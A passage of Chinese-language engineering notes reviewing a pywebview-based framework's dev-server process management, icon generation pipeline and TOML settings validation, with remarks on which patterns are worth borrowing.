**④ `commands/dev` 的进程管理**：`_wait_for_port` 用 `socket.create_connection(('127.0.0.1',port),0.2)` 轮询 + `process.poll()` 检测提前退出 + 超时；`_stop` 跨平台——Windows `taskkill /PID /T /F` 杀进程树，Unix `os.killpg` 先 SIGTERM 后 5s 超时 SIGKILL。**借鉴**：pywebview 应用若需同时拉起前端 dev server，这套「端口探活 + 进程树清理」是完整范式（对应技能「验证后清理残留进程」纪律）。

**⑤ `commands/icon.generate_icons`**：PIL 校验源图正方形且 ≥512、LANCZOS 缩放 1024、生成 png/ico（7 尺寸）/icns、逐个校验非空、`os.replace` 原子落盘。**借鉴**：桌面应用图标生成的标准流程，可用于打包前准备资源。

**⑥ `settings.py` 的配置校验**：11 个 frozen dataclass 分层（项目/窗口/开发/存储/更新/兼容/框架/Python/路径），`Settings.load` 用 `_table`/`_required_text`/`_valid_version`/`_ratio`/`_integer`/`_boolean`/`_safe_relative_path` 8 个助手做 TOML 解析与校验，8 个路径派生属性统一 `app_data_dir`/`frontend_dir`/`asset_dir` 等。**借鉴**：配置分层 + 路径派生是 pywebview 应用组织用户数据的好范式。

> **实证小结**：PPX 的「所有代码」可分三层消化——① pywebview 直接相关（bridge/application/services/system，正文 §四~五 + 续-1）；② 可借鉴的工程化机制（instance/paths/project/storage/update/spec，正文续-2~4 + 本附录 ①②③）；③ 框架内部脚手架（cli/scaffold/settings/build/icon，附录 A 索引 + 本附录 ④⑤⑥）。三层都逐符号覆盖，没有「看了等于没看」的悬空文件。
